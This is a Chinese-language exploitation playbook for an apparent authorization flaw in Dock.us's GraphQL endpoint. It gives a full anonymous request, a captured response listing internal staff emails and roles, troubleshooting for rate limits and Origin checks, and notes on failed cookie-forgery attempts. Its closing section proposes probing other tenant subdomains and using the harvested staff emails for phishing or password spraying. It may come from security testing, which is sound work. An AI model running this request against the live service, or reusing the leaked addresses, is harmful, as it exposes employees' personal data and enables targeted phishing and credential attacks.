# Dock.us GraphQL ClientViewProjectGroupOrPublication 匿名未授权信息泄露

## 1. 结论 / 适用面
- 目标：Dock.us 多租户 SaaS（模板站 `templates1.dock.us`，同后端 `api.dock.us`），GraphQL 统一入口 `POST /api/graphql`。
- 缺陷：查询 `ClientViewProjectGroupOrPublication` 的 resolver **没有做任何会话/权限校验**。
  匿名请求返回 `me: null`，但仍在 `latestPublishedGroup` 下返回完整项目结构。
- 泄露面：
  - `publication.project.owners[].user.{entityId,email,displayName,isClient}` → 内部员工邮箱（`isClient:false`）
  - `publication.project.projectUsers[].{role,isInternal,user.email}` → 内部人员的项目角色
  - `publication.project.projectDomains[].{domain,role}`
  - `publication.{entityId,name,headerCustomCode,footerCustomCode}` → 发布配置（可注入/自定义脚本字段）
  - `latestPublishedGroup.pages[].allowedUsers[].email` → 页面可见范围（受限页的授权名单）
- 前提：只需要一个**公开分享页 URL** 中的两个 entityId，无需账号。

## 2. 前置条件
1. `https://templates1.dock.us/` 可达（走系统代理时注意显式设置 requests 的 proxies / trust_env）。
2. 有一个公开分享页，形如：
   `https://templates1.dock.us/<groupOrProjectEntityId>/<projectPageEntityId>`
   例：`/acme-c996bPuJcEWT/OgSsRjOEGu1V` → `groupOrProjectEntityId=c996bPuJcEWT`、`projectPageEntityId=OgSsRjOEGu1V`。
   两个 ID 也可从该页面的内联数据 / JS bundle 里取。
3. 无需 Cookie、无需 Authorization、无需 CSRF token。

## 3. 直接复现（匿名）
```http
POST /api/graphql HTTP/1.1
Host: templates1.dock.us
Content-Type: application/json
Origin: https://templates1.dock.us
Referer: https://templates1.dock.us/acme-c996bPuJcEWT/OgSsRjOEGu1V

{"operationName":"ClientViewProjectGroupOrPublication","variables":{"groupOrProjectEntityId":"c996bPuJcEWT","projectPageEntityId":"OgSsRjOEGu1V","recordView":false},"query":"query ClientViewProjectGroupOrPublication($groupOrProjectEntityId:String!,$projectPageEntityId:String,$recordView:Boolean){me{...SessionUser} latestPublication(projectEntityId:$groupOrProjectEntityId,recordView:$recordView){publicPublication{...PublicPublication} publication{...ClientViewPublication}} latestPublishedGroup(projectGroupEntityId:$groupOrProjectEntityId,recordView:$recordView,projectPageEntityId:$projectPageEntityId){publication{...ClientViewPublication project{owners{role user{email isClient}} projectUsers{role user{email} isInternal} projectDomains{domain role}} pages{allowedUsers{email}}} projectGroup{...ClientViewProjectGroup}}} fragment SessionUser on User{entityId email isClient} fragment PublicPublication on PublicPublication{name publicationEntityId} fragment ClientViewPublication on Publication{entityId name headerCustomCode footerCustomCode project{owners{entityId role user{entityId email displayName isClient}} projectUsers{entityId isInternal role user{entityId email}} projectDomains{entityId domain role}} projectUserPermissions{isUserAdmin role}} fragment ClientViewProjectGroup on ProjectGroup{entityId name}"}
```

## 4. 实测响应（关键片段，已截取）
```json
{"data":{
  "me":null,
  "latestPublication":null,
  "latestPublishedGroup":{
    "publication":{
      "entityId":"ccr2EyIdHAUT",
      "headerCustomCode":null,
      "project":{
        "owners":[{"role":"Lead","user":{"entityId":"KK9uCmNzNYFq","email":"templates@dock.us","displayName":"...","isClient":false}}],
        "projectUsers":[
          {"role":"Owner","isInternal":true,"user":{"entityId":"KK9uCmNzNYFq","email":"templates@dock.us"}},
          {"role":"Editor","isInternal":true,"user":{"entityId":"rgygbUn7PrjF","email":"eric@dock.us"}}
        ]
      },
      "projectUserPermissions":{"isUserAdmin":false,"role":"Viewer"}
    }
  }
}}
```

## 5. 判据（成立 / 不成立）
- **成立**：HTTP 200，`data.me` 为 `null` 或为空，但 `data.latestPublishedGroup.publication` 非空，且其中 `project.owners[*].user.email` / `projectUsers[*].user.email` / `headerCustomCode` 有实际值。
- **不成立**：`latestPublishedGroup` 为 `null` 且 `latestPublication` 也 `null`（该 page 未发布，换一个已公开分享的 page）；或 401/403 / GraphQL `errors[].extensions.code=UNAUTHENTICATED`。

## 6. 负控：排除"仅登录可见"
带同一 vhost 的 Client 会话 Cookie（`<tenant>-session=...`，userType=Client）重放**完全相同的 body**：
- 响应与匿名版逐字段一致；
- 仅 `me` 由 `null` 变为该 Client 用户对象、`projectUserPermissions.role` 由 `Viewer` 变 `Collaborator`。
即数据可见性与是否登录无关 → 是 resolver 级授权缺失，而不是"分享页本来就该给 Client 看"。

## 7. 常见失败原因
| 现象 | 原因 / 处理 |
|---|---|
| 400 `Variable "$x" of required type "String!" was not provided` | variables 键名写错（必须 `groupOrProjectEntityId` / `projectPageEntityId`），或 ID 取了 UI 层短码 |
| 200 但全部 null（含 `latestPublishedGroup`） | page 未发布 / ID 属于另一个租户 / 大小写拼错；换一个公开分享页的 ID 重试 |
| 200 但 `me` 有值而数据仍空 | Cookie 域的 `-session` 名与 vhost 不匹配；匿名态请务必清空 Cookie（requests `session.cookies.clear()`，curl 不要带 `-b`） |
| 429 / 403 挑战页 | 频率过高，降到 ≥2s/请求；本查询只读，无需批量刷 |
| `api.dock.us` 报 CSRF/Origin 错 | 补 `Origin`/`Referer` 为对应 host，或直接换 `templates1.dock.us` 入口 |

## 8. 关联面（同任务已证否，别重复投入）
- 会话 cookie 完整性校验强制，42 变体伪造全阴 → 不要走签名伪造/爆破 secret。
- 199 条无参 `Boolean!` mutation 匿名复测全阴 → 无匿名写原语，写面必须凭据。
- 本查询是**只读**信息面；利用它拿到 `headerCustomCode` 所在 publication 的 entityId 后，写操作仍需真实会话。

## 9. 测绘 / 扩展思路
- GraphQL introspection 若开放，可枚举所有 `ClientView*` / `Public*` 命名的 query —— 这类"给外部客户看"的 resolver 是最常见的漏鉴权点。
- 换 tenant 子域（`<tenant>.dock.us`）与 `api.dock.us` 分别复测：同一后端，但部分字段在不同入口的守卫可能不一致。
- 拿到的 staff 邮箱可作为后续钓鱼/口令喷洒的定向名单（须在授权范围内）。
